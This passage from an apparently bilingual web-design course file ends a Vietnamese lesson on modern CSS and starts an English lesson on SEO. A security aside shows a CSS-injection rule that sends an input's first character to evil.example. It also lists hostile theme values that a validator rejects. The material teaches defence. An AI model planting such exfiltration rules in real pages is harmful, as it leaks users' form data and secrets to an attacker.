
@supports selector(:has(a)) {
  .card:has(img) { display: grid; grid-template-columns: 96px 1fr; }
}
<span class="tok-comment">/* trình duyệt không hiểu :has() thì bỏ qua nguyên khối */</span>

@supports (container-type: inline-size) {
  .slot { container-type: inline-size; }
}</code></pre>
<p>Nhớ quy tắc của CSS: nếu <strong>một</strong> selector trong danh sách phân cách bằng dấu phẩy không hợp lệ (ví dụ trình duyệt cũ không biết <code>:has()</code>), <strong>cả luật bị bỏ</strong>, kể cả các selector cũ đứng cùng. Vì thế đừng gộp selector mới với selector cũ trong cùng một luật. Trang <code>06-supports.html</code> dùng <code>CSS.supports()</code> để in ra trình duyệt của bạn có tính năng nào.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — thử trên Chrome thấy đẹp rồi nộp.</strong> Bạn chỉ mở trang bằng một trình duyệt, nên không biết giám khảo hay khách hàng mở bằng gì. Cách tránh: mở thêm ít nhất một trình duyệt khác (Firefox hoặc Safari/Edge), hỏi bản thân "nếu <code>:has()</code> không chạy thì trang còn dùng được không?", và đảm bảo câu trả lời là "còn".</p></div>

<h3>Góc kẻ xấu: CSS cũng có thể bị lợi dụng để lấy trộm dữ liệu</h3>
<p>CSS nghe vô hại, nhưng nếu kẻ xấu chèn được CSS vào trang của bạn (ví dụ trang cho người dùng dán "giao diện tuỳ chỉnh", hoặc lọc XSS nhưng quên thuộc tính <code>style</code>), selector thuộc tính kết hợp <code>url()</code> có thể rò rỉ dữ liệu. Đây là kỹ thuật gọi là <strong>CSS injection / CSS exfiltration</strong> (chèn CSS / đánh cắp dữ liệu qua CSS):</p>
<pre><code class="language-css">input[value^="a"] { background: url(https://evil.example/log?first=a); }
<span class="tok-comment">/* KẺ XẤU chèn được CSS: nếu ô có value bắt đầu bằng "a" thì trình duyệt tự gọi URL này */</span></code></pre>
<p>Ý tưởng: nếu giá trị một ô bắt đầu bằng chữ "a", trình duyệt <em>tự</em> gửi một yêu cầu tới máy chủ của kẻ xấu; lặp lại cho từng ký tự là có thể đoán dần một chuỗi bí mật trong thuộc tính. Không cần chạy JavaScript.</p>
<p><strong>Cách phòng:</strong> (1) không cho người dùng chèn CSS thô hay thuộc tính <code>style</code>; (2) với giao diện tuỳ chỉnh thì <strong>chỉ nhận giá trị đã kiểm</strong>, ví dụ màu dạng <code>#rrggbb</code> (regex bạn đã học ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-9-validate-form">bài 3.9</a>); (3) đặt Content-Security-Policy giới hạn nơi trang được tải ảnh/CSS; (4) đừng để bí mật (token) nằm trong thuộc tính HTML đọc được. Đoạn kiểm tra màu dưới đây là logic thuần, chạy bằng Node (<code>07-theme-validate.mjs</code>); trong trình duyệt bạn gọi nó trước <code>setProperty</code>:</p>
<div class="out">"#0B57D0"                                        =&gt; {"ok":true,"css":"--brand: #0b57d0"}
"#c62828"                                        =&gt; {"ok":true,"css":"--brand: #c62828"}
"red"                                            =&gt; {"ok":false,"ly_do":"không phải #rrggbb"}
"url(https://evil.example/log?x=1)"              =&gt; {"ok":false,"ly_do":"không phải #rrggbb"}
"#fff; } body { display:none"                    =&gt; {"ok":false,"ly_do":"không phải #rrggbb"}
"red;background:url(//evil.example/p.png)"       =&gt; {"ok":false,"ly_do":"không phải #rrggbb"}</div>
<p>Chỉ hai màu đúng dạng <code>#rrggbb</code> qua được; tên màu, <code>url(...)</code>, và chuỗi cố "thoát" khỏi khai báo đều bị chặn. Đoạn trên minh hoạ nguyên tắc "kiểm tra theo danh sách cho phép" chứ không phải bộ lọc hoàn chỉnh cho mọi hệ thống.</p>
<div class="callout danger">Nhớ: <strong>không bao giờ</strong> ghép chuỗi người dùng nhập thẳng vào CSS hay vào <code>style.setProperty</code>. Muốn cho người dùng chọn màu, hãy cho họ chọn từ bảng màu có sẵn hoặc kiểm bằng regex như trên.</div>

<h3>Chạy thử từng bước: tự mắt thấy sáu công cụ</h3>
<p>Tạo thư mục <code>bai-a3</code>, chép toàn bộ tệp từ <code>chay/wed201c-d7-3-css-hien-dai/</code> vào đó (hoặc gõ lại từng đoạn trong bài). Dùng Chrome hoặc Edge, mở bằng Live Server (xem <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-5-web-chay-the-nao">bài 1.5</a>) hoặc bấm đúp tệp. Máy Mac hay Windows đều làm được.</p>
<p><strong>Bước 1 — Biến và chế độ tối.</strong> Mở <code>01-bien-theme.html</code>. Bấm <em>F12</em> (hoặc chuột phải → Inspect), chọn tab <strong>Elements</strong>, bấm thẻ <code>&lt;html&gt;</code>; ở khung <strong>Styles</strong> bạn thấy mọi biến <code>--bg</code>, <code>--brand</code>…. Nhấp vào giá trị <code>--brand</code>, gõ <code>#c62828</code>: nút đổi sang đỏ ngay, không tải lại trang. Rồi mở menu ba chấm của DevTools → <strong>More tools → Rendering</strong>, tìm ô <em>Emulate CSS media feature prefers-color-scheme</em> và chọn <em>dark</em>: cả trang tối theo. Bấm nút <em>Đổi sáng / tối</em>: trong Elements bạn thấy <code>&lt;html data-theme="dark"&gt;</code> xuất hiện; tab <strong>Application → Local storage</strong> có khoá <code>theme</code>. Tải lại trang: không nháy sáng.</p>
<p><strong>Bước 2 — :has().</strong> Mở <code>02-has.html</code>. Gõ <code>abc</code> vào ô Email: viền và chữ đỏ (ô đã gõ mà sai); sửa thành <code>a@b.vn</code>: hết đỏ. Hai thẻ đầu: chỉ thẻ có ảnh chia hai cột — thử xoá thẻ <code>&lt;img&gt;</code> trong Elements, thẻ lập tức về một cột. Tick ô <em>Bật nền tối (không JS)</em>: cả trang tối mà <strong>không có dòng JavaScript nào</strong> (xem phần <code>&lt;style&gt;</code>, luật <code>:root:has(#toi:checked)</code>).</p>
<p><strong>Bước 3 — Container query.</strong> Mở <code>03-container.html</code>. Hai thẻ giống hệt nhau: một ở cột trái hẹp (xếp dọc), một ở cột chính rộng (xếp ngang). Kéo góc dưới phải của khung nét đứt (thuộc tính <code>resize</code>) để thu hẹp khung phải dưới khoảng 440px (420px nội dung cộng padding và viền): thẻ nhảy về xếp dọc dù bạn không đổi cửa sổ. Trong Elements, Chrome/Edge thường hiện một nhãn <em>container</em> cạnh <code>div.slot</code>. Để ý cỡ chữ tiêu đề cũng co giãn nhờ <code>cqi</code>.</p>
<p><strong>Bước 4 — Nesting.</strong> Mở <code>04-nesting.html</code>, rồi đổi dòng <code>&lt;link&gt;</code> sang <code>04-phang.css</code> và tải lại: trang phải trông hệt nhau. Chọn một <code>.card</code> trong Elements và xem khung Styles hiển thị các luật lồng thế nào. Thu hẹp cửa sổ dưới 600px: padding của thẻ nhỏ lại (luật <code>@media</code> lồng bên trong).</p>
<p><strong>Bước 5 — Layers.</strong> Mở <code>05-layers.html</code>: nút đang xanh (cách B). Mở <code>&lt;style&gt;</code>, comment cách B và bỏ comment cách A rồi tải lại: nút chuyển <strong>đỏ</strong> vì <code>.toolbar .btn.primary</code> (0,3,0) mạnh hơn <code>.btn</code> (0,1,0) khi không có layer. Trong khung Styles bạn thường thấy tên layer hiện cạnh luật.</p>
<p><strong>Bước 6 — Hỗ trợ.</strong> Mở <code>06-supports.html</code>: danh sách ✅/❌ cho thấy trình duyệt <em>của bạn</em> hỗ trợ gì. Mở thêm bằng một trình duyệt khác và so sánh. Dòng cuối (<code>animation-timeline</code>) là ví dụ của tính năng mới — kết quả tuỳ máy.</p>
<p><strong>Bước 7 — Chạy các chương trình Node.</strong> Mở terminal trong thư mục <code>bai-a3</code> (cần Node.js) và chạy từng lệnh; output phải giống các khối ở trên:</p>
<pre><code class="language-bash">node 01-bien-css.mjs
node 02-specificity.mjs
node 03-layers.mjs
node 04-container.mjs
node 05-audit.mjs
node 06-contrast.mjs
node 07-theme-validate.mjs</code></pre>
<p>Tệp <code>05-audit.mjs</code> là công cụ "kiểm toán token": đếm biến khai báo, số lần dùng <code>var()</code> và số dòng có màu viết cứng. Output thật trên hai tệp đầu:</p>
<div class="out">01-theme.css     khai báo biến: 23 | dùng var(): 12 | dòng màu viết cứng: 0 | color-scheme: có | prefers-color-scheme: có | @layer: không | @container: không
04-nesting.css   khai báo biến:  0 | dùng var():  8 | dòng màu viết cứng: 1 | color-scheme: không | prefers-color-scheme: không | @layer: không | @container: không</div>
<p>Hãy chạy nó lên CSS của đồ án của bạn: nếu cột "dòng màu viết cứng" còn lớn, đó là chỗ nên chuyển sang biến.</p>

<h3>🎯 Đề thi hay hỏi</h3>
<p>Thành thật: đề TE của môn thiên về cú pháp CSS cơ bản, đơn vị, box model, selector. Các tính năng hiện đại ở bài này hiếm khi xuất hiện nguyên xi, nhưng cú pháp biến CSS, <code>@media</code>, specificity và pseudo-class thì có thể gặp, và PE có thể cần bạn làm chế độ tối hay bố cục co giãn. Dưới đây là các câu mình tự viết theo kiểu tình huống (không phải đề thật).</p>
<ol>
<li><strong>Câu 1.</strong> Cách khai báo đúng một biến CSS lưu màu chủ đạo? A) <code>$brand: red;</code> B) <code>--brand: red;</code> C) <code>var brand = red;</code> D) <code>@brand: red;</code><br><strong>Đáp án: B.</strong> Biến CSS luôn bắt đầu bằng <code>--</code>. A là cú pháp Sass, D là cú pháp Less — hai bẫy hấp dẫn nhất.</li>
<li><strong>Câu 2.</strong> Dùng biến <code>--brand</code> làm màu chữ thế nào? A) <code>color: --brand;</code> B) <code>color: var(--brand);</code> C) <code>color: $(--brand);</code> D) <code>color: get(--brand);</code><br><strong>Đáp án: B.</strong> Phải gọi qua <code>var()</code>; A thiếu <code>var()</code> nên trình duyệt bỏ qua khai báo.</li>
<li><strong>Câu 3.</strong> <code>.card:has(img)</code> chọn phần tử nào? A) Mọi <code>img</code> trong <code>.card</code> B) <code>.card</code> có chứa ít nhất một <code>img</code> C) <code>.card</code> nằm trong một <code>img</code> D) <code>img</code> đứng ngay sau <code>.card</code><br><strong>Đáp án: B.</strong> Phần trước <code>:has()</code> là thứ được chọn. A là cái bẫy: đó là <code>.card img</code>.</li>
<li><strong>Câu 4.</strong> Đoạn nào chạy khi hệ điều hành bật chế độ tối? A) <code>@media (dark-mode: on)</code> B) <code>@media (prefers-color-scheme: dark)</code> C) <code>@media (color: dark)</code> D) <code>@dark { }</code><br><strong>Đáp án: B.</strong> Tên đặc trưng là <code>prefers-color-scheme</code>; chỉ B là đặc trưng và giá trị đều hợp lệ. C dùng đặc trưng có thật là <code>color</code> (đo số bit màu) nhưng <code>dark</code> không phải giá trị của nó. A và D không có trong CSS.</li>
<li><strong>Câu 5.</strong> Thẻ nằm ở cột hẹp phải xếp dọc, ở cột rộng xếp ngang, trong cùng một cửa sổ. Dùng gì? A) <code>@media (min-width)</code> B) <code>@container</code> trên khung bọc thẻ C) <code>!important</code> D) <code>float</code><br><strong>Đáp án: B.</strong> Media query đo cửa sổ nên không phân biệt hai chỗ (A là phương án hấp dẫn nhất).</li>
</ol>
<p><strong>Dạng PE mẫu:</strong> "Nút bấm phải đổi màu theo chế độ sáng/tối của hệ điều hành". Hướng làm đúng:</p>
<pre><code class="language-css"><span class="tok-comment">/* Đề PE mẫu: nút tự đổi màu theo chế độ sáng/tối */</span>
:root { --btn: #0b57d0; }
@media (prefers-color-scheme: dark) { :root { --btn: #8ab4f8; } }
.btn { background: var(--btn); }</code></pre>
<p>Lỗi hay mất điểm: viết màu cứng ở <code>.btn</code> thay vì qua biến; gõ sai <code>prefers-color-scheme</code>; quên đóng ngoặc <code>}</code> của <code>@media</code>; đặt biến ở <code>.btn</code> trong khi cần ở <code>:root</code>. Mẹo loại trừ khi làm trắc nghiệm: thấy "kích thước của cửa sổ" nghĩ <code>@media</code>; thấy "kích thước của khung chứa/cha" nghĩ <code>@container</code>; thấy <code>--</code> hay <code>var(</code> nghĩ biến CSS. Ôn cả đề trong <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d6-1-on-te">bài T.1</a>.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li><strong>Design tokens</strong>: nhà thiết kế định nghĩa màu/khoảng cách/cỡ chữ trong Figma, lập trình viên phản chiếu thành biến CSS ở <code>:root</code>. Thiết kế đổi một token thì code đổi một dòng. Nhiều đội cấm viết màu cứng ngoài tệp token.</li>
<li><strong>Chế độ tối</strong>: ưu tiên theo hệ điều hành, kèm nút chọn tay lưu vào <code>localStorage</code>. Framework như Bootstrap 5.3 hỗ trợ sẵn qua thuộc tính <code>data-bs-theme</code> (xem <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-4-bootstrap">bài 4.4</a>).</li>
<li><strong>Thành phần dùng lại</strong>: thư viện UI của công ty (card, bảng giá) thường dùng container query để thành phần tự đúng ở mọi chỗ đặt; media query dành cho khung trang.</li>
<li><strong>Trình duyệt mục tiêu</strong>: đội thoả thuận một danh sách trình duyệt cần hỗ trợ (hay lấy từ số liệu người dùng thật), rồi chọn tính năng theo Baseline. Trong code review, câu "tính năng này có chạy trên trình duyệt mục tiêu không?" rất phổ biến.</li>
<li><strong>Tailwind/React</strong>: các framework tiện ích như Tailwind (khoá <a href="/courses/tailwind-css">Tailwind CSS</a>) và cách đặt style trong React (<a href="/courses/react/learn?lessonSlug=rx-13-2-hook-styling">react bài 13.2 — styling</a>) đều đứng trên cùng những khái niệm: biến CSS, container, layer. Học chắc CSS gốc thì chuyển sang chúng rất nhanh. Site dùng Next.js như cuongthai.com cũng vậy (xem khoá <a href="/courses/nextjs">Next.js</a>).</li>
<li><strong>Muốn đào sâu việc tổ chức CSS:</strong> <a href="/courses/web-foundations/learn?lessonSlug=wf-12-3-css-architecture">web-foundations bài 12.3</a>; về responsive tổng quát: <a href="/courses/web-foundations/learn?lessonSlug=wf-3-5-responsive">web-foundations bài 3.5 — Thiết kế responsive</a>.</li>
</ul>
<div class="note-ct">Với một site như cuongthai.com: thêm chế độ tối nghĩa là gom mọi màu vào biến trước (việc chính), rồi mới thêm khối <code>prefers-color-scheme</code> và nút chọn. Đảo thứ tự thì sẽ sửa hàng trăm chỗ.</div>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
<li><strong>"Biến CSS khác biến Sass thế nào?"</strong> Trả lời ngắn: biến Sass bị biên dịch và biến mất trước khi chạy; biến CSS sống trong trình duyệt, kế thừa theo cây phần tử, đổi được lúc chạy bằng JavaScript hay DevTools, nên làm được theme động. Thêm một câu về bẫy "biến trỏ biến chốt tại nơi khai báo" sẽ gây ấn tượng.</li>
<li><strong>"Container query khác media query chỗ nào? Khi nào dùng?"</strong> Media query đo cửa sổ; container query đo khung chứa gần nhất có <code>container-type</code>. Dùng media cho khung trang, container cho thành phần dùng lại ở nhiều chỗ. Nhắc thêm: nó đo <em>content box</em> và không tạo kiểu cho chính khung chứa.</li>
<li><strong>"Trang web hỗ trợ chế độ tối thế nào, và tránh nháy ra sao?"</strong> Biến CSS + <code>prefers-color-scheme</code> + <code>color-scheme</code>; thêm nút chọn tay lưu <code>localStorage</code>, đặt <code>data-theme</code> bằng script nhỏ trong <code>&lt;head&gt;</code> trước lần vẽ đầu; kiểm tương phản từng cặp màu.</li>
<li><strong>Bonus:</strong> "Cascade layers giải quyết vấn đề gì?" — cho bạn tự quyết thứ tự ưu tiên giữa CSS của mình và thư viện mà không cần <code>!important</code> hay selector dài; nhớ thêm rằng với <code>!important</code> thứ tự bị đảo.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Lấy trang đồ án (hoặc <code>01-bien-theme.html</code>) và chạy <code>node 05-audit.mjs ten-file-css-cua-ban.css</code> (đặt tệp cạnh <code>05-audit.mjs</code>). Ghi lại số dòng "màu viết cứng".</li>
<li>Gom mọi màu lặp lại vào 5–6 biến ở <code>:root</code> (<code>--bg</code>, <code>--text</code>, <code>--brand</code>…), thay chỗ dùng bằng <code>var()</code>. Chạy lại audit: số dòng màu cứng phải giảm rõ.</li>
<li>Thêm khối <code>@media (prefers-color-scheme: dark)</code> đổi giá trị biến và <code>color-scheme: light dark</code>. Bật Emulate dark trong DevTools để xem; sửa mọi chỗ còn chói.</li>
<li>Chạy <code>06-contrast.mjs</code> với màu của bạn (sửa bảng màu trong tệp): mọi cặp chữ thường phải từ 4,5:1.</li>
<li>Chọn một thành phần (thẻ sản phẩm/bài viết) của đồ án, bọc nó bằng khung có <code>container-type: inline-size</code> và viết một <code>@container</code> đổi bố cục dọc ↔ ngang.</li>
</ol><p><strong>Đạt khi:</strong> trang đổi sáng/tối theo Emulate của DevTools mà không còn chữ khó đọc; <code>06-contrast.mjs</code> in "ĐẠT" cho mọi cặp chữ thường của bạn; thẻ đổi bố cục khi kéo khung (không đổi cửa sổ); và bạn nói được một câu vì sao dùng container thay vì media ở chỗ đó.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Custom property (biến CSS)</span><span class="v">Giá trị đặt tên bắt đầu bằng <code>--</code>, dùng bằng <code>var()</code>, kế thừa theo cây.</span></div>
<div class="kv"><span class="k">Design token (token thiết kế)</span><span class="v">Giá trị thiết kế có tên (màu, khoảng cách) dùng làm nguồn chung cho cả đội.</span></div>
<div class="kv"><span class="k">prefers-color-scheme (ưa chế độ màu)</span><span class="v">Media feature cho biết người dùng chọn sáng hay tối ở hệ điều hành.</span></div>
<div class="kv"><span class="k">:has() (có chứa)</span><span class="v">Lớp giả chọn phần tử theo những gì nằm bên trong hoặc đứng cạnh nó.</span></div>
<div class="kv"><span class="k">Container query (truy vấn khung chứa)</span><span class="v">Điều kiện <code>@container</code> dựa trên kích thước khung chứa thay vì cửa sổ.</span></div>
<div class="kv"><span class="k">Nesting (lồng nhau)</span><span class="v">Viết luật con bên trong luật cha; <code>&amp;</code> chỉ selector cha.</span></div>
<div class="kv"><span class="k">Cascade layer (tầng cascade)</span><span class="v">Nhóm luật có thứ tự ưu tiên do <code>@layer</code> khai báo, xét trước specificity.</span></div>
<div class="kv"><span class="k">Baseline</span><span class="v">Nhãn tóm tắt mức hỗ trợ của bốn trình duyệt chính (mới có sẵn, có sẵn rộng rãi).</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Biến CSS (<code>--ten</code> + <code>var()</code>) kế thừa theo cây, đổi được lúc chạy; biến trỏ biến chốt giá trị ở nơi khai báo.</li>
<li>Chế độ tối = đổi giá trị biến bằng <code>prefers-color-scheme</code>, thêm <code>color-scheme</code> và nút chọn tay; luôn kiểm tương phản từng cặp màu.</li>
<li><code>:has()</code> chọn phần tử đứng trước nó theo điều kiện bên trong ngoặc; specificity bằng đối số mạnh nhất; viết hẹp.</li>
<li>Container query đo content box của khung chứa gần nhất có <code>container-type</code>: dùng cho thành phần, còn <code>@media</code> cho khung trang.</li>
<li>Nesting dùng <code>&amp;</code> cho selector cha, không ghép chuỗi như Sass; <code>@layer</code> cho bạn tự xếp ưu tiên, tầng sau thắng, không layer thắng layer, <code>!important</code> đảo chiều.</li>
<li>Tra Baseline/caniuse trước khi dùng, bọc tính năng mới bằng <code>@supports</code>, và không bao giờ đưa chuỗi người dùng nhập thẳng vào CSS.</li>
</ul>

<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/CSS/Using_CSS_custom_properties" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">MDN — Using CSS custom properties</span><span class="lc-sub">Cú pháp var(), giá trị dự phòng và kế thừa của biến CSS, có ví dụ.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/CSS/:has" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">MDN — :has()</span><span class="lc-sub">Cú pháp, ví dụ và giới hạn của :has(), kèm bảng tương thích trình duyệt.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/CSS/CSS_containment/Container_queries" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">MDN — Container queries</span><span class="lc-sub">Cách đặt container-type, viết @container và dùng đơn vị cqi/cqw.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/CSS/@layer" target="_blank" rel="noopener">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">MDN — @layer</span><span class="lc-sub">Cách khai báo thứ tự layer và quy tắc ưu tiên, kể cả với !important.</span></span>
</a>
<a class="link-card" href="https://web.dev/baseline" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">web.dev — Baseline</span><span class="lc-sub">Giải thích nhãn Newly available / Widely available và cách dùng khi chọn tính năng.</span></span>
</a>
<h3>📚 Tài liệu đầy đủ</h3>
<ul>
<li><a href="/courses/web-foundations/learn?lessonSlug=wf-12-4-tokens-theming">web-foundations bài 12.4 — Token thiết kế và chế độ sáng/tối</a>: dựng hệ token và chế độ tối từ số 0 trong một dự án, bổ sung cho bài này.</li>
<li><a href="/courses/web-foundations/learn?lessonSlug=wf-12-3-css-architecture">web-foundations bài 12.3 — Đặt tên và tổ chức CSS</a>: cách đặt tên class và chia tệp để CSS không rối khi dự án lớn.</li>
<li><a href="/courses/web-foundations/learn?lessonSlug=wf-3-5-responsive">web-foundations bài 3.5 — Thiết kế responsive</a>: nền media query và bố cục đáp ứng, nối với phần container query ở trên.</li>
<li><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-4-seo-hieu-nang">Bài A.4 — SEO và hiệu năng</a>: bài kế tiếp trong phần nâng cao.</li>
</ul>
</div>
`,
    },
    {
      title: "A.4 — SEO basics, meta tags, Open Graph and Core Web Vitals|||A.4 — SEO cơ bản, thẻ meta, Open Graph và Core Web Vitals",
      slug: "wed201c-d7-4-seo-hieu-nang",
      type: "DOCUMENT",
      isFreePreview: true,
      description: "Học thẻ title/description, heading, URL thân thiện, Open Graph cho Facebook/Zalo, robots.txt, sitemap.xml, LCP/INP/CLS và tối ưu ảnh/phông, có script chạy thật.",
      content: `
<div class="ml-en">
<span class="eyebrow">WED201c · Advanced · Lesson A.4 · SEO and Core Web Vitals</span>
<h2>A page nobody can find, preview or load quickly is a page nobody uses: SEO basics, share cards and Core Web Vitals in one lesson</h2>
<p class="lead">Building a page is half the job. The other half is making sure <strong>search engines can understand it</strong> (SEO = Search Engine Optimization), that it <strong>looks good when someone pastes the link into Facebook or Zalo</strong> (Open Graph), and that it <strong>loads fast and does not jump around</strong> (Core Web Vitals: LCP, INP, CLS). When you finish, you can fix the <code>&lt;head&gt;</code> of any page, write <code>robots.txt</code> and <code>sitemap.xml</code>, read a Lighthouse report, and say exactly why an image or a font makes a page slow.</p>

<h3>Where this lesson sits in the course (and why it is worth it)</h3>
<p>This lesson is <strong>beyond the syllabus</strong>: the TE and PE are unlikely to ask about <code>og:image</code> or LCP; the foundations (title, alt, headings, viewport) are what usually appears. Those foundations are inside the syllabus: <code>&lt;title&gt;</code>, headings, <code>alt</code> and link text belong to <strong>MOOC 1 – Module 3</strong> (accessibility and publishing, <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-8-tro-nang-xuat-ban">lesson 1.8</a>, and semantic HTML in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-6-dom-ngu-nghia">lesson 1.6</a>); responsive images belong to <strong>MOOC 4 – Modules 1–2, session 8</strong> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-3-anh-chu-linh-hoat">lesson 4.3</a>). Lesson <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">A.2</a> explained how the browser paints a page; here we <em>measure</em> the result with three numbers that Google publishes.</p>
<p>Three real situations:</p>
<ul>
<li><strong>Your SWP391 team project</strong> goes online. The lecturer pastes the link into the class Zalo group and the preview shows a grey box and the text "Untitled". That looks careless, and it is fixed with five lines in <code>&lt;head&gt;</code>.</li>
<li><strong>OJT at a company.</strong> The marketing team says "the landing page is slow on phones and the ads budget is wasted". You will be asked to open Lighthouse and say what is wrong. Today you learn to do that.</li>
<li><strong>A real site such as cuongthai.com.</strong> It is built with Next.js, which can put the title and share tags into the HTML on the server. In the hands-on you will open "View page source" on a real site and look for them yourself.</li>
</ul>
<div class="callout ok">Already known, not repeated here: how the browser builds the DOM and paints (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">A.2</a>), the <code>viewport</code> meta tag (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-2-media-query">4.2</a>), <code>srcset</code> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-3-anh-chu-linh-hoat">4.3</a>). The Courses track already has a measuring lesson: <a href="/courses/web-foundations/learn?lessonSlug=wf-14-4-performance">web-foundations 14.4 — Measuring performance</a>. For the full SEO and analytics craft, see the course <a href="/courses/seo-analytics">SEO &amp; Analytics for the Web</a>.</div>

<h3>The big picture: three "readers" visit your page, and each wants something different</h3>
<p>Imagine your page is a shop. Three kinds of visitors walk in, and none of them is just "a human with a mouse".</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">The search crawler — like a librarian who files your book</div><div class="lz-nsub">A bot (Googlebot) downloads your page, reads <code>&lt;title&gt;</code>, headings, text, links and decides what the page is about. If it cannot understand or reach the page, nobody finds it through search. Tools: head tags, headings, <code>robots.txt</code>, <code>sitemap.xml</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">The share-preview bot — like a shop-window dresser</div><div class="lz-nsub">When you paste a link into Facebook, Zalo or Messenger, a bot fetches the page and builds the little card (picture, title, summary). It reads the <strong>Open Graph</strong> tags. Tool: <code>og:</code> meta tags.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">The real person on a mid-range phone — like a customer who leaves if the queue is long</div><div class="lz-nsub">They want the main picture to appear fast, the button to react when tapped, and the text not to jump while reading. These three feelings are measured as <strong>LCP, INP, CLS</strong>. Tools: image/font optimisation, less JavaScript, reserved space.</div></div></div>
</div>
<p>How a page gets into Google, step by step:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Crawl</span><span class="lz-d">The bot finds a URL (from a link or from your sitemap), checks <code>robots.txt</code>, and downloads the HTML.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Render</span><span class="lz-d">It builds the page like a browser does (including running JavaScript, which can be queued and slower).</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Index</span><span class="lz-d">It stores what the page is about in a huge catalogue. A page not in the index can never be shown.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Rank and show</span><span class="lz-d">For each search it picks the best pages and shows a title and snippet. The searcher decides whether to click.</span></div>
</div>
<p>Two honest warnings. First, nobody outside the search company knows the exact ranking formula, so be suspicious of anyone who "guarantees page one". Second, Google says page experience (speed and stability) is <em>one</em> of many signals; helpful content that matches what people search for matters more. So we do the basics well and stop there.</p>

<h3>1. The &lt;head&gt;: the page's ID card</h3>
<p>The <code>&lt;head&gt;</code> is invisible on the page but is the first thing bots and share bots read. A solid template for every page:</p>
<pre><code class="language-html">&lt;!-- Template for the &lt;head&gt; of every page (change the content per page) --&gt;
&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;meta name="viewport" content="width=device-width, initial-scale=1"&gt;
  &lt;title&gt;Tên trang — Tên site&lt;/title&gt;
  &lt;meta name="description" content="1–2 câu mô tả đúng nội dung trang này."&gt;
  &lt;link rel="canonical" href=&quot;https://example.com/duong-dan-chinh-thuc"&gt;
  &lt;meta property="og:type" content="website"&gt;
  &lt;meta property="og:title" content="Tên trang"&gt;
  &lt;meta property="og:description" content="Mô tả ngắn khi chia sẻ."&gt;
  &lt;meta property="og:image" content="https://example.com/anh/chia-se-1200x630.jpg"&gt;
  &lt;meta property="og:url" content="https://example.com/duong-dan-chinh-thuc"&gt;
  &lt;meta name="twitter:card" content="summary_large_image"&gt;
&lt;/head&gt;
&lt;body&gt;&lt;/body&gt;
&lt;/html&gt;</code></pre>
<table>
<thead><tr><th>Tag</th><th>Who reads it</th><th>What it does</th></tr></thead>
<tbody>
<tr><td><code>&lt;title&gt;</code></td><td>Browser tab, bookmarks, search results</td><td>The headline of the page. Make it unique per page, start with what the page <em>is</em>, put the site name last. Google may rewrite it when it thinks another title fits the search better.</td></tr>
<tr><td><code>meta name="description"</code></td><td>Search results</td><td>A candidate for the grey snippet under the title. It is <strong>not a ranking factor</strong>; its job is to convince a human to click. Google may show its own text instead.</td></tr>
<tr><td><code>&lt;html lang="…"&gt;</code></td><td>Screen readers, translation, search</td><td>Declares the language so a screen reader uses the right pronunciation.</td></tr>
<tr><td><code>meta charset</code> / <code>viewport</code></td><td>Browser</td><td>Correct accents (UTF-8) and correct width on phones. Without the viewport tag, Google's mobile checks and your layout both suffer.</td></tr>
<tr><td><code>link rel="canonical"</code></td><td>Search engines</td><td>"If this content has several URLs (for example with <code>?utm_source=</code>), THIS one is the main." It is a hint, not a command.</td></tr>
<tr><td><code>meta name="robots" content="noindex"</code></td><td>Search engines</td><td>"Do not show this page in search results." Use for thank-you pages, internal pages, staging copies.</td></tr>
</tbody>
</table>
<p><strong>Practical lengths:</strong> a title of about 50–60 characters and a description of about 120–160 characters (common rules of thumb, not laws: Google truncates by pixel width, not by a fixed character count, so wide letters are cut earlier than narrow ones). The script <code>03-audit.mjs</code> in the hands-on section already prints the title length (the good page: 43 characters).</p>
